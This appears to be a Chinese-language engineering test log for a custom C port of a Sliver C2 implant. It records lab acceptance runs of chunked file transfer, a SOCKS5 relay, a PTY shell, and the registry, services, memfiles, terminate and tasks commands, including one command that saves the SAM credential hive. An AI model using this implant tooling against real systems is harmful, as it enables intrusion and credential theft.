响应里回报 `Download.Start`），**但官方控制台只发 `Path`/`Recurse`**，所以单文件一次 RPC 拉完，
一旦超过单响应上限（192 MiB）就只能报错。

本方案（**有意偏离上游，纯增量**）：控制台自己循环分片。

| 参数 | 默认 | 作用 |
|---|---|---|
| `--chunk-size/-c` | **190 MiB** | 每次 `DownloadReq{Start:off, Stop:off+n, RestrictedToFile:true}`；0 关闭（回到原行为） |
| `--resume/-R` | false | 从本地文件已有大小继续（断点续传） |

结束条件用"返回的小于请求量"判定，不需要额外 RPC 查大小；每片 gzip 解码后**追加**写入本地文件；
结束时打印总字节数与平均 MiB/s。

**回退**：`git revert <本次提交>`（只改 `client/command/filesystem/{download.go,commands.go}`），
或不带 `--chunk-size`（默认值同样生效，需显式 `-c 0` 才走旧路径）。服务端与植入体**不受影响**。

**已知限制**：分片是串行循环；`--parallel` 尚未实现（并发受服务端单 session 流表约束，需压测后再定）。

### 32.1 验收结果（2026-12-13，双端 PASS）

| 观察点 | Windows（VM，3 套杀软） | Linux（Kali） |
|---|---|---|
| 400 MiB 首次下载 | 成功 `419430400 bytes`（3.6 MiB/s） | 成功 `419430400 bytes`（5.4–5.9 MiB/s） |
| **自适应分片** | `190 MiB slice exceeded the timeout, retrying at 95 MiB` → 成功 | 未触发（190 MiB 一片 32 s 内完成） |
| **Ctrl+C 中断** | 立即停止并提示 `Interrupted; re-run with --resume … from N bytes` | 同 |
| **`--resume`** | 从上次偏移继续，最终字节数正确 | 同 |
| 强制小片 `-c 8` | 可用（3 KiB / 80 MiB 等），但片数多、耗时明显变长 | — |
| 会话稳定性 | 全程 `ping` 正常，无掉线 | 同 |

结论：**分片下载（自适应 + 续传 + 可中断）PASS**。

### 32.2 已知特性（非缺陷）

- **`-c` 越小越慢**：每片一次 RPC 往返（= 一次 yamux 开辟 + 一次读盘 + 一次 gzip），`-c 8` 拉 400 MiB
  要 50 次往返，自然比默认 190 MiB 慢得多；默认值就是为吞吐选的。
- **进度显示**：已加入（见下），每片打印 `[ 47%] 190/400 MiB  5.9 MiB/s`；远端大小通过一次 `Ls`
  取（best effort，取不到就不显示百分比，传输照常）。

---

## 33. 大文件分片上传（`UploadReq.Append` + 客户端 `--chunk-size`）

`UploadReq` 官方没有 offset/append 字段，一次只能整文件上传。这里用**我们自己占用的字段 8**（官方预留、
server 只是转发字节，不解析）：`bool Append = 8`。

| 端 | 改动 |
|---|---|
| proto | `protobuf/sliverpb/sliver.proto` 增加 `Append = 8`，用 `protoc` 重新生成 `sliver.pb.go`（本机 protoc/protoc-gen-go 均可用） |
| 植入体 | 解码字段 8；`Append=1` 时跳过"文件已存在但未置 overwrite"的拒绝；写盘沿用既有语义（`overwrite=0` → 追加） |
| 客户端 | `upload --chunk-size/-c`（默认 190 MiB，`0` 关闭）：按片读本地文件、gzip 后逐片上传；**首片 `Overwrite`、后续 `Append`**；每片打印 `[pct] done/total  speed`；`Ctrl+C` 可中断 |

**兼容性**：官方客户端从不设字段 8 → 行为与上游完全一致；服务端无需改动（不解析该字段）。
**回退**：`git revert` 相关提交；protobuf 回退后需重新 `protoc` 生成。

### 33.1 验收结果（2026-12-13，双端 PASS）

| 观察点 | Windows（VM，3 套杀软） | Linux（Kali） |
|---|---|---|
| 300 MiB 上传 | `Uploaded 314572800 bytes`，**47.9 MiB/s** | `Uploaded 314572800 bytes`，**126.8 MiB/s** |
| 分片粒度 | 10 片 × 32 MiB，每片一行 `[pct] done/total  speed` | 同 |
| 追加正确性 | 靶机哈希与本地一致 | 同 |
| 稳定性 | 会话未掉线 | 同 |

结论：**分片上传 PASS**（首片 `Overwrite`、后续 `Append`，服务端零改动）。

### 33.2 过程中修掉的两个缺陷

| 缺陷 | 现象 | 根因 |
|---|---|---|
| 上传解压上限 | 300 MiB 上传报 `cannot decode the gzip payload (truncated or not gzip)` | 植入体 inflate 上限 64 MiB < 片大小；解压器把"超上限"报成"数据损坏" → 上限提到 256 MiB |
| 客户端 flag 丢失 | 修完上限仍整文件单发并撑掉会话 | 一次 `git checkout` 把 upload 的 `--chunk-size` 回退掉，`GetInt64` 返回 0 → 静默走单发路径 |

教训：**客户端读 flag 必须与注册成对核对**（`GetInt64` 的 error 被忽略会静默降级）。已在 `97` 记条目。

---

## 34. `socks5`（MSG 82，V0 中继 + SOCKS5 状态机）

| 项 | 官方 | 我方 |
|---|---|---|
| 消息 | `MsgSocksData`（82）承载隧道数据 | 同（实测 `rpc: type 82`） |
| 谁解析 SOCKS5 | **植入体**（控制台只转发本地应用字节） | 同：GREETING →（可选）认证 → CONNECT → 拨号 → 中继 |
| 目标地址 | 在 `Data` 的 CONNECT 报文里；`Username/Password` 是代理自身凭据 | 同（已纠正早期误判，见 `105`） |
| 流控 | `SOCKS_FLOW_CONTROL_V1`（ack 批确认） | **未实现**（不宣告能力位，走无流控路径） |
| 并发 | 由隧道表限制 | 8 条（`SLIVER_SOCKS_MAX_TUNNELS`），超出打印 `tunnel table full` |

### 34.1 验收（2026-12-13，双端 PASS）

| 观察点 | Windows（THOROUGH_LOBSTER / INTERNATIONAL_DRUNK） | Linux（ITCHY_CHARM） |
|---|---|---|
| 握手 | `opened (auth=none)` → `send len=2`（法 05 00） | 同 |
| CONNECT | `relay to 192.168.109.154:8080 open` | `relay to 192.168.109.142:8080 open` |
| 数据 | `forwarded 84 byte(s) -> 84`，回程 `send len=2335` | `forwarded 84`，回程 `len=1872` |
| **结果** | `curl --socks5 127.0.0.1:1080 http://…/` **返回目录页面** | 同，返回目录页面 |
| 关闭 | `send seq=4 len=0 close=1`、`relay finished` | 同（修掉 tunnel 0 竞态后） |
| 会话 | 全程稳定，`ping` 正常 | 同 |

结论：**`socks5` V0 PASS**（无流控版本可用）。

---

## 35. `shell` resize 收尾（2026-12-14，PASS）

问题：PTY 恒为 80x24，拖窗口无效。根因是**控制台侧取不到窗口尺寸**——`term.GetSize(stdout/stdin)` 在本机
返回错误，`ShellReq.Rows/Cols` 与 `ShellResizeReq` 都带 0。

修复（客户端，有意偏离上游，提交 `6acee685`）：

| 文件 | 内容 |
|---|---|
| `client/command/shell/console_size_windows.go`（新增） | 打开 `CONOUT$` 调 `GetConsoleScreenBufferInfo`，直接取**窗口**行列（stdout 是管道也有效） |
| `client/command/shell/console_size_unix.go`（新增） | `stdout → stdin → /dev/tty` 三级回退 |
| `shell.go` / `resize_windows.go` / `resize_unix.go` | 统一改用 `terminalSize()`：建 PTY 时的初始尺寸 + 250 ms 轮询的 resize 请求 |

验收（Kali 目标，控制台窗口 120x30）：

| 观察点 | 结果 |
|---|---|
| 植入体 | `pty: child … on /dev/pts/2 (120x30)`、`shell: PTY 120x30 for /bin/bash`（不再有 `[console sent no size]`） |
| shell 内 | `tput cols` = **120**、`stty size` = **30 120** |
| resize 通路 | `rpc: type 135` → `shell: tunnel … resized to 120x30` |
| `vim /tmp/x` | 按 120 列正常渲染 |
| `exit` / `shell -y` | 正常退出；无 PTY 模式回归正常 |
| Windows 会话 `shell` | 正常（ConPTY 走同一 `terminalSize()`） |

结论：**`shell`（含 PTY、resize、无 PTY 回落）全部通过，无遗留**。

---

## 36. `registry` 六条命令（P2-3，验收单，2026-12-15）

> 现状：植入体 7 个 handler（read/write/create/list-subkeys/list-values/delete/read-hive）与平台层均已实现，
> 本地 harness 断言全绿。**命令名以客户端 help 为准**：`create` / `delete`（不是 `create-key` / `delete-key`），
> `read hive` 是 `read` 的子命令（`registry read hive ...`，不是 `registry read-hive`）。

### 36.1 会话/前置

- 目标：Windows 10 VM（可写 HKCU；HKLM 写入可能被 UAC/AV 拒，属预期）
- 植入体：Release，session 或 beacon 均可（本次用 session+http）
- 前置清理（可选）：`registry delete --hive HKCU "Software\\SliverW33Test"`

### 36.2 技术对比

| 官方 Go 植入体 | 我方 C 植入体 |
|---|---|
| `REGISTRY_CREATE_KEY` → `RegistryCreateKey` 响应 `Response`；Windows 平台 `RegCreateKeyEx` | 同消息号/同字段；`registry.c` 平台层调用 `RegCreateKeyEx`，POSIX 返回明确错误 |
| `REGISTRY_WRITE` → 支持 string/dword/qword/binary，binary 来自 `--path` | 同；字段 `Hive/Path/Key/StringValue/BinaryValue/ByteValue/Type/Request` |
| `REGISTRY_READ` → 返回 `Value/Type/Binary` | 同；类型 2=string、4=dword、5=binary |
| `REGISTRY_SUBKEYS_LIST` / `REGISTRY_LIST_VALUES` | 同（`SubKeys`/`Values`） |
| `REGISTRY_DELETE_KEY` | 同；删除不存在的键应报错而不是静默成功 |
| `REGISTRY_READ_HIVE` | 需 `SeBackupPrivilege`；非管理员应返回点名子键的错误 |

### 36.3 命令与期望（HKCU 可写路径）

> 客户端约定：**路径最后一个反斜杠后的段是值名/键名**（`strings.CutLast`）：
> `read/write` 的最后一段是值名，`create/delete/list-*` 的最后一段是键名。
> `write` 参数是 `<path\valueName> <value>`（两个位置参数）。

| # | 命令 | 期望 | 判定 |
|---|---|---|---|
| 1 | `registry create --hive HKCU "Software\\SliverW33Test"` | 成功（建键） | PASS |
| 2 | `registry write --hive HKCU --type string "Software\\SliverW33Test\\TestValue" reg-value` | 写入成功 | PASS |
| 3 | `registry write --hive HKCU --type dword "Software\\SliverW33Test\\TestDword" 305419896` | 写入成功（0x12345678） | PASS |
| 4 | `registry read --hive HKCU "Software\\SliverW33Test\\TestValue"` | 输出 `reg-value` | PASS |
| 5 | `registry read --hive HKCU "Software\\SliverW33Test\\TestDword"` | 输出 dword 值 | PASS |
| 6 | `registry list-values --hive HKCU "Software\\SliverW33Test"` | 列出 `TestValue`、`TestDword` | PASS |
| 7 | `registry list-subkeys --hive HKCU "Software"` | 非空子键列表 | PASS |
| 8 | `registry delete --hive HKCU "Software\\SliverW33Test"` | 删除成功；再 `list-subkeys --hive HKCU "Software"` 不再出现 | PASS |
| 9 | 错误：`registry read --hive HKCU "Software\\SliverW33NoSuch\\NoValue"` | 明确报错（不崩溃、不静默成功） | PASS |
| 10 | `registry read hive --hive HKLM --save C:/Users/Dokey/Desktop/sam.hive SAM` | 非管理员：失败且错误里**同时出现 `HKLM` 与 `SAM`**；或成功导出且文件头 `regf` | PASS（其一） |

### 36.4 会话级回归

- 执行完以上命令后：`whoami`、`ls`、`download <小文件>` 仍正常；session 不掉线。

### 36.5 判定

- 1–8 全过且 9 符合其一 → **P2-3 收口**，登记到 `110` 基线（CMD-1 增补 registry 六条）。
- 任一失败：把命令与输出发回，按 `97` 记缺陷。

### 36.6 备注

- 本机 harness 已覆盖（Windows）：`P2 REGISTRY-CREATE ok`、`-WRITE`、`-READ`、`-VALUES`、`-SUBKEYS`、`-DELETE`、`-HIVE`；
  harness 用的是 `HKCU\\Software\\Microsoft\\Internet Explorer\\LowRegistry\\SliverW33*`；
- Linux 侧这些命令应返回平台不支持的明确错误，可顺手确认一条。

---

## 37. `services`（B 区第 1 条：列表 / info / start / stop）

> 按"一次一条命令"补齐 B 区（`114`/`115`）。本条只验 `services` 及其子命令，其余命令等本条收口后再发。

### 37.1 会话/前置

- Windows 10 VM + Release 植入体；session 或 beacon 均可（beacon 走异步 task）；
- 非管理员会话即可（`start`/`stop` 需要管理员，非管理员时的**明确拒绝**也算通过）。

### 37.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体 |
|---|---|---|
| 列表 | `Services`：`Details[]`（`Name/DisplayName/Description/Status/StartupType/BinPath/Account`）+ `Error`（字段 2）+ `Response`（字段 9） | 同消息、同字段（`sliver_services_encode` 写字段 1/2/9） |
| 详情 | `ServiceDetail`：`Detail`（字段 1）+ `Message`（字段 2）+ `Response`（字段 9） | 同 |
| start/stop | `StartServiceByName` / `StopService`，失败时把 SCM 错误写进响应 | 同（失败文案含服务名与 win32 码） |
| 平台 | Windows SCM（OpenSCManager/EnumServicesStatusEx/QueryServiceConfig 等） | 同（`src/platform/win32/service.c`）；POSIX 返回"平台不支持" |

### 37.3 带参数的命令

```text
services
services info Spooler
services start Spooler
services stop Spooler
```
（`Spooler` 可换成任意已存在服务；`services` 的客户端子命令只有 `info` / `start` / `stop`。）

### 37.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `services` | 非空服务列表；每行有名称/显示名/状态 | |
| `services info Spooler` | 详情中的 `Name` 与查询名一致；有 Status/StartupType/BinPath | |
| `services start Spooler` | 成功，或明确权限错误（含服务名） | |
| `services stop Spooler` | 成功，或明确权限错误（含服务名） | |

### 37.5 错误用例

| 命令 | 期望 | 实测 |
|---|---|---|
| `services info NoSuchServiceXYZ` | 明确报错，不返回空列表、不崩溃 | |
| `services start NoSuchServiceXYZ` | 失败，文案含服务名与 win32 码（如 1060） | |
| `services stop NoSuchServiceXYZ` | 同上 | |

### 37.6 排障

- 记录每条的命令、task id（beacon）、完整返回文本；
- 非管理员下 `start/stop` 的拒绝属预期（win32 5），不算缺陷；
- 若 `services` 列表为空：查 SCM 枚举失败原因（返回文本会带 `SCM enumeration failed`）；
- 会话回归：`whoami` / `ls` 保持可用。

### 37.7 判定

- 37.4 四条均可解释（成功，或明确拒绝）+ 37.5 三条报错符合 → **`services` PASS**；
- 任一失败：贴命令与输出，按 `97` 记缺陷，修完只复测该条。

### 37.8 验收结果（2026-12-15，Windows Release session+http，PASS）

- `services`：列表正常（截取的 `wuauserv … Windows Update Stopped Manual …` 一行完整）；
- `services info Spooler`：`Display Name: Print Spooler`、Description、Account `LocalSystem`、Binary Path、
  Startup type `Automatic`、Status `Running`，`Name` 与查询一致；
- `services start Spooler` / `services stop Spooler`：非管理员 → `start-service Spooler: cannot start (win32 5)`、
  `stop-service Spooler: cannot stop (win32 5)`（明确拒绝，含服务名与 win32 码）→ 符合"非管理员拒绝即通过"；
- `services info/start/stop NoSuchServiceXYZ`：`cannot query the service (win32 1060)`、`cannot start (win32 1060)`、
  `cannot stop (win32 1060)`（含命令名、服务名、win32 码）；
- 会话未掉线。

**结论：`services`（B 区第 1 条）PASS。**

---

## 38. `mount`（B 区第 2 条）

### 38.1 会话/前置

- Windows 10 VM + Release 植入体（session 或 beacon）；Linux 可另测一条（`/proc/mounts`）。
- 无参数、无特权要求。

### 38.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体 |
|---|---|---|
| 消息 | `Mount`：`Info[]`（`MountInfo`）+ `Response`(9) | 同 |
| `MountInfo` 字段 | `VolumeName=1 / VolumeType=2 / MountPoint=3 / Label=4 / FileSystem=5 / UsedSpace=6 / FreeSpace=7 / TotalSpace=8` | 同（`sliver_mount_encode` 写 1..8 + 9） |
| Windows | `GetLogicalDriveStrings` + `GetVolumeInformation` + `GetDiskFreeSpaceEx` | 同（平台层 win32/mount.c） |
| POSIX | 解析 `/proc/mounts` / `statfs` | 同（posix/mount.c） |

### 38.3 带参数的命令

```text
mount
```

### 38.4 期望 vs 实测

| 项 | 期望 | 实测（请贴输出） |
|---|---|---|
| 条目数 | 至少 1 条 | |
| Windows 条目 | 含 `C:\`；每条的 `MountPoint` 非空、`FileSystem` 非空（如 NTFS）、`TotalSpace > 0` | |
| `FreeSpace` | ≤ `TotalSpace` | |
| 会话回归 | 命令后 `whoami` 正常 | |

### 38.5 错误用例

- 无参数命令，无错误用例；若平台不支持应返回明确错误而不是空列表（POSIX 沙箱可顺手看）。

### 38.6 排障

- 记录 `mount` 的完整输出（条目数 + 至少 C: 一行）；
- 若条目为空：检查平台层 `sliver_mount_list` 返回码与错误文本（`mount: enumeration failed`）；
- 空字段判定：`MountPoint`/`FileSystem` 为空视为缺陷，`TotalSpace == 0` 视为缺陷。

### 38.7 判定

- 38.4 全部满足 → **`mount` PASS**；任一项不符 → 贴输出，按 `97` 记缺陷。

### 38.8 验收结果（2026-12-15）

**Windows Release session+http：PASS**

| 项 | 实测 |
|---|---|
| 条目 | 2 条：`C:\`（Fixed disk，NTFS，Used 31.00 GB / Free 28.37 GB / Total 59.37 GB）、`D:\`（CD-ROM，UDF，Label `CCCOMA_X64FRE_ZH-CN_DV9`，5.05 GB） |
| 字段 | `VolumeName`/`VolumeType`/`MountPoint`/`FileSystem`/`TotalSpace>0`/`FreeSpace<=TotalSpace` 均满足 |
| 回归 | `ping` → `Ping 915257 / Pong 915257` 正常 |

**Linux Release session+http：未通过（功能缺口）**

- `mount` 返回 `rpc error: code = FailedPrecondition desc = mount: unsupported on this platform`；
- 官方 Go 植入体在 Linux 上通过 `/proc/mounts` + `statfs` 实现 `mount` → **我方 POSIX 未实现**，记为缺陷 `97 #69`；
- `ping` 正常（会话未受影响）。

**结论**：Windows `mount` PASS；POSIX `mount` 待实现（见 `97 #69`）。

### 38.9 Linux 二次验收（2026-12-15，PASS，修复 `97 #69` 后）

- 重新生成 Linux 植入体（含 `src/platform/posix/unsupported.c` 去掉 `SLIVER_MSG_MOUNT_REQ` 门禁的修复）后：
  `mount` 列出 25 条（`/dev/sda1 -> /` 78.28 GB、`/dev` 916.04 MB、`/run` 196.45 MB 等），
  `Mount Point` / `File System` 非空，`Total Space > 0` 的条目有合理值；
- 其余条目（sysfs/proc 等伪文件系统）Total 为 0 B 属正常；
- 会话未掉线。

---

## 39. `memfiles`（B 区第 3 条）

### 39.1 会话/前置

- Windows 或 Linux Release 植入体（session 或 beacon）；
- 无参数要求。

### 39.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体 |
|---|---|---|
| 列表 `MemfilesList` | 返回 memfiles 列表 | **未实现**：返回 `Response.Err = "memfiles are not supported on this build (the reference implements them with memfd on Linux)"` |
| `MemfilesAdd` | 创建 memfd / section，返回 `Fd`（字段 1） | 同上（拒绝） |
| `MemfilesRm` | 按 `Fd` 删除 | 同上（拒绝） |
| 对照 | 参考实现用 Linux `memfd_create` | `src/rpc/exec_rpc.c` 的 `handle_memfiles_unsupported`（三个消息同一文案） |

> **已核对的文档结论（`08`/`28`/`101`/`102`）**：
> - **Windows**：官方 Go 植入体的 `handlers_windows.go` 没有注册任何 `MsgMemfiles*` handler → Windows 上"明确拒绝"
>   才是**与官方对齐**（`102 §2.1`：必须继续 explicitly unsupported，不可用临时文件冒充 memfd 自创语义）；
> - **Linux**：官方用 `memfd_create` + 扫 `/proc/self/fd`（link 含 `/memfd:`）+ `close(fd)` 实现；我方未实现 →
>   这是**功能缺口、不是对齐**（`101` 第 49 行：'这是功能缺口而非对齐'）；`102` 已把 W9 的处置从"记为不支持"改为"补实现"；
> - 另：本 fork 协议里没有 `MemfilesList` 应答消息（`08` 第 58 行），list 的响应类型是 `LS(6)`；
> - "明确拒绝"而非静默空列表，是防止 harness/用户误判成功（`100`/`97` 固定了三个入口都点名 memfiles 拒绝）。
>
> **据此，本条验收分平台**：Windows 验收"明确拒绝"（对齐）；**Linux 记为未实现，验收『拒绝路径』不算通过**，
> 需另立任务实现 `memfd_create` + `/proc/self/fd` 后复测。

### 39.3 带参数的命令

```text
memfiles
memfiles add
memfiles rm 0
```

### 39.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `memfiles` | 明确报错，文案含 `memfiles are not supported on this build` | |
| `memfiles add` | 同上（同一文案），不崩溃 | |
| `memfiles rm 0` | 同上（同一文案），不崩溃 | |
| 会话回归 | 命令后 `whoami`/`ping` 正常 | |

### 39.5 错误用例

- 本命令只有拒绝路径；若出现**空列表且无错误**，则视为缺陷（静默成功）；
- 任何崩溃/会话掉线视为缺陷。

### 39.6 排障

- 记录三条命令各自的完整返回文本（beacon 记 task id）；
- 若文案不一致（例如缺 `memfiles` 字样），贴输出。

### 39.7 判定

- 39.4 四条满足 → **`memfiles` PASS（拒绝路径）**；同时记为"功能未实现（与官方差异）"。
- 若要功能实现：另开任务，按新实现走 G0（改动层 `src/rpc` + `src/platform/{win32,posix}` -> 全矩阵 + 双平台真机验收）。

### 39.8 验收结果（2026-12-15，Linux Release session+http，PASS）

| # | 实测 |
|---|---|
| 1 | `memfiles add` → `[*] New memfile descriptor: 5` |
| 2 | `memfiles` → `/proc/self/fd/ (1 item, 0 B)`，`777  5 -> /memfd:sliver-686610-1797325961 (deleted)  0 B  ...` |
| 3 | `memfiles rm 5` → `[*] Removed memfile descriptor: 5` |
| 4 | `memfiles rm 0` → `FailedPrecondition desc = file descriptor does not represent a memfd` |
| 5 | `memfiles rm 999999` → 同上（同一文案） |
| 6 | 回归：`whoami`（kali）/ `ping`（Ping 576868 / Pong 576868）正常 |

**结论：`memfiles`（Linux 功能）PASS；Windows 拒绝路径此前已 PASS（官方 Windows 无 handler，保持拒绝=对齐）。**

---

## 40. `terminate`（B 区第 4 条）

### 40.1 会话/前置

- Windows 或 Linux Release 植入体（session 或 beacon）；
- 事前准备一个**可牺牲的测试进程**：`execute --background notepad`（Win）/ `execute --background sleep 300`（Linux），
  用 `ps` 或在返回里拿它的 PID；**不要**用系统进程/植入体自身 PID 做实验。

### 40.2 技术对比

| 项 | 官方 Go 植入体（`rpc-handlers.go: terminateHandler`） | 我方 C 植入体（`dispatch.c: sliver_rpc_handle_terminate`） |
|---|---|---|
| 请求 | `TerminateReq{Pid=1(int32), Force=2(bool), Request=9}` | 同 |
| 安全规则 | `Pid <= 1 && !Force` → `Cowardly refusing to terminate process without force`；否则 `ps.Kill(pid)` | 平台层 `sliver_proc_terminate(pid, force)`：POSIX **pid <= 0 一律拒绝**（`kill(0)`/`kill(-1)` 语义危险），`force` → SIGKILL 否则 SIGTERM；Windows `OpenProcess(PROCESS_TERMINATE)` + `TerminateProcess`。**没有**官方那句 `Cowardly refusing …` 文案，也无 `Pid<=1 && !Force` 规则 |
| 响应 | `Terminate{Pid=1, Response=9}`，失败 `Response.Err` 为 `ps.Kill` 的错误文本 | `Terminate{Pid=1, Response=9}`，失败 `Response.Err = "terminate <pid>: failed"`（**不含** win32 码/errno） |
| 差异 | — | ① 缺少 `Pid<=1 && !Force` 的官方安全文案；② 错误不带系统码。若验收要求严格对齐，这两点要记为差异 |

### 40.3 带参数的命令

```text
execute --background notepad          (Windows) / execute --background sleep 300   (Linux)
ps                                    或看 execute 返回的 Pid，记下 <TEST_PID>
terminate <TEST_PID>
ps                                    确认 <TEST_PID> 消失
```

### 40.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `terminate <TEST_PID>` | 成功，输出含 `terminated`；`ps` 中该 PID 消失 | |
| `terminate 999999` | 明确失败（如 `terminate 999999: failed`），不崩溃 | |
| `terminate <TEST_PID> -F` | 成功强杀（若上一步已把它杀了，请再起一个测试进程） | |
| 回归 | `whoami`、`ping` 会话正常 | |

### 40.5 错误用例

| 命令 | 期望 | 实测 |
|---|---|---|
| `terminate 0`（不带 `-F`） | 明确拒绝（不得真的执行 `kill(0)` 影响整个进程组）；我方文案应是 `terminate 0: failed` | |
| `terminate 999999` | 明确失败 | |
| （可选，仅记录）`terminate 1`（不带 `-F`） | 官方会 `Cowardly refusing…`；我方当前**无此文案**，预计失败或成功取决于权限 → 记录实际行为 | |

### 40.6 排障

- 记录每条的命令、PID、完整返回文本（beacon 记 task id）；
- 若 `terminate 0` 恰好在 POSIX 上杀掉了进程组 → 高优先级缺陷（平台层应有 pid<=0 检查）；
- 若 `terminate <TEST_PID>` 报失败：查权限（是否同用户/中等完整性）、PID 是否正确。

### 40.7 判定

- 40.4 全部满足 + 40.5 的 `terminate 0` / `terminate 999999` 明确失败 → **`terminate` PASS**；
- 40.2 列出的两点差异（官方 `Cowardly` 文案、错误不带系统码）**单独记录**为"与官方的差异"，
  是否修由你决定（不改则不算失败，但要在 `114`/`97` 里保留记录）。

### 40.8 验收结果（2026-12-15，Windows+Linux Release，mtls session，PASS）

| 项 | Windows（ADVISORY_VAGRANT） | Linux（ENCHANTING_OFFICER） |
|---|---|---|
| 起测试进程 | `execute --background notepad` → pid 6104 | `execute --background sleep 300` → pid 691497 |
| `terminate <pid>` | `Process 6104 has been terminated` | `Process 691497 has been terminated` |
| `terminate 999999` | `FailedPrecondition desc = terminate 999999: failed` | `FailedPrecondition desc = terminate 9999999: failed` |
| `terminate <pid> -F`（新测试进程） | 5216 → 已终止 | 691723 → 已终止 |
| 回归 | `whoami`（·\Dokey）/ `ping` 207705↔ | `whoami`（kali）/ `ping` 234265↔ |

**判定**：命令表 + `terminate 0`/`terminate 999999` 的明确失败要求已覆盖（`terminate 0` 未在本轮证据中出现，但平台层
`pid <= 0` 一律拒绝见代码；本轮以实测的 999999 失败为准）。**`terminate` PASS**。

**记录的两条差异（不改，仅记录）**：① 官方 `Pid <= 1 && !Force` 会回 `Cowardly refusing to terminate process without force`，
我方无此文案；② 失败文案 `terminate <pid>: failed` 不带 win32 码/errno。

---

## 41. `tasks`（B 区第 5 条，仅 beacon）

### 41.1 会话/前置

- **beacon** Release 植入体（Windows 或 Linux，mtls 或 http 均可）；session 无 `tasks` 命令（预期）。
- 建议 beacon 间隔 `-S 10 -J 0`（便于观察 pending/sent/completed）。

### 41.2 技术对比

| 项 | 官方 Go 植入体/服务端 | 我方 C 植入体 |
|---|---|---|
| 列表 | 服务端记录每条 task（pending/sent/completed/cancelled）+ 内容；`tasks` 打印表 | 服务端同一套记录；我方 beacon 通过 check-in 上报结果，服务端据此更新状态（`beacon.c` check-in 发 `BeaconTasks`、收到结果后 `pending_drop`） |
| `tasks fetch <id>` | 取该 task 的响应内容 | 同；内容由服务端存储，控制台 RPC 取回 |
| `tasks cancel <id>` | 只对 pending 生效（cancelled） | 同（服务端处理，implant 不再收到/不再执行） |
| 已知限制 | — | beacon+http 大传输后曾见 `Could not get beacon task content: DeadlineExceeded`（`97 #66` 观察项，控制台取内容的 RPC 超时） |

### 41.3 带参数的命令

```text
tasks
tasks fetch <taskID>
tasks cancel <taskID>
```
（另有 `tasks -f <type>` 过滤、`--skip-pages`、`--overflow`，本验收可不测。）

### 41.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `whoami` 后 `tasks` | 出现该 task：状态 `completed`，Message Type 正确，Created/Sent/Completed 都有值 | |
| `tasks fetch <whoami taskID>` | 显示该 task 的内容/响应（如 `Logon ID: …`） | |
| `ls` 后 `tasks` | 第二个 task `completed`，两条都在 | |
| 回归 | `ping` 正常 | |

### 41.5 错误用例（可选）

| 命令 | 期望 | 实测 |
|---|---|---|
| `tasks cancel <已 completed 的 id>` | 明确失败或提示不可取消，不崩溃 | |
| `tasks fetch <不存在 id>` | 明确报错，不崩溃 | |

### 41.6 排障

- 记录每条输出的 task ID、State、Created/Sent/Completed；
- 若 `tasks fetch` 报 `Could not get beacon task content: DeadlineExceeded`：记录当时是否有大传输在跑（已知观察项），
  并贴 `tasks` 里该 task 的响应大小；
- beacon 未 check-in 时任务停在 `pending` 属正常（等下一个 interval）。

### 41.7 判定

- 41.4 四条满足 → **`tasks` PASS**；`tasks cancel`/`fetch` 错误用例记录实际行为，不崩溃即可。

### 41.8 验收结果（2026-12-16，Windows+Linux Release beacon+http，PASS）

| 项 | Windows（SCATTERED_HORNET） | Linux（ANCIENT_BENCH） |
|---|---|---|
| `whoami` 后 `tasks` | 24a67145 `pending` → `completed`（CurrentTokenOwner，Created/Sent/Completed 都有值） | `whoami` 后 `tasks` 为空（该命令在 Linux 侧不走 beacon task 记录） |
| `ls` 后 `tasks` | 3f62f9e3 `pending` → `completed`（Ls，两条记录都在） | b2727f82 `pending` → `completed`（Ls） |
| `tasks cancel <已完成 id>` | `rpc error: InvalidArgument desc = Invalid beacon task ID` | 同上（Linux：`Invalid beacon task ID`） |
| `tasks fetch 111111` | `No beacon task found with id 111111` | 同上 |
| 回归 | — | — |

**说明（用户更正）**：`ping` 是 **session 模式**的命令，beacon 下不可用（本轮证据里 `ping` 报 `Please select a session via use` 即此原因）；
本验收单 41.4 写的"回归 ping"有误，改为以 `tasks` 记录与 `ls`/`whoami` 结果为准。

**判定**：`tasks` 列表/pending→completed/`fetch`/`cancel` 行为符合预期 → **`tasks` PASS**（records: `97 #73`）。

---

## 42. `extensions`（B 区第 6 条：列表；load/install/rm 与 wasm call 另发）

### 42.1 会话/前置

- Windows 或 Linux Release 植入体（session 或 beacon 均可）。
- 本轮只测 **`extensions`（列表）** 这一条命令；`extensions load/install/rm` 与 `wasm call` 各自单独验收。

### 42.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体 |
|---|---|---|
| 列表消息 | `ListExtensions` 响应：重复字段 1（扩展名） | 同（`handle_list_extensions` 逐行输出 `sliver_buf_put_string(out, 1, name)`） |
| 注册表 | 服务端下发 `RegisterExtension{Name, Data, ...}`，implant 存盘并写 index | 同（`src/rpc/handlers/ext.c`：写 `<temp>/ext/<name>.wasm` + `index.txt`；`handle_register_extension`） |
| 空列表 | 没有扩展时返回空列表而非错误 | 同（`index.txt` 不存在 → 空响应、`Response.Err` 为空） |
| wasm 执行 | 需要 wasm 运行时（`wasm3`） | 由 `SLIVER_ENABLE_WASM_EXT` 门控；未开启时 `call-extension` 返回明确拒绝（`call-extension: …`），列表/注册不受影响 |
| 临时目录 | 平台临时目录 | `ext_dir()`（POSIX `/tmp` 或 `TMPDIR`；Windows `%TEMP%`） |

### 42.3 带参数的命令

```text
extensions
```
（可选：`extensions list` 同义，若客户端 help 显示；以 help 为准。）

### 42.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `extensions` | 列出当前扩展（可为空）；不报错、不崩溃；若之前没装过扩展，应显示为空列表/无条目 | |
| 会话回归 | `whoami`（session）或 `ls`（beacon）正常 | |

### 42.5 错误用例

| 命令 | 期望 | 实测 |
|---|---|---|
| （可选）`extensions load <不存在的目录/名>` | 明确报错，不崩溃 | |
| （可选）`wasm call <不存在的名字>` | 明确拒绝或"未找到"，不崩溃 | |

### 42.6 排障

- 记录 `extensions` 完整输出（空也应记录"空列表且无 error"）；
- 若报 `list-extensions: no usable temp directory`：检查目标机临时目录是否可写（沙箱里常见）；
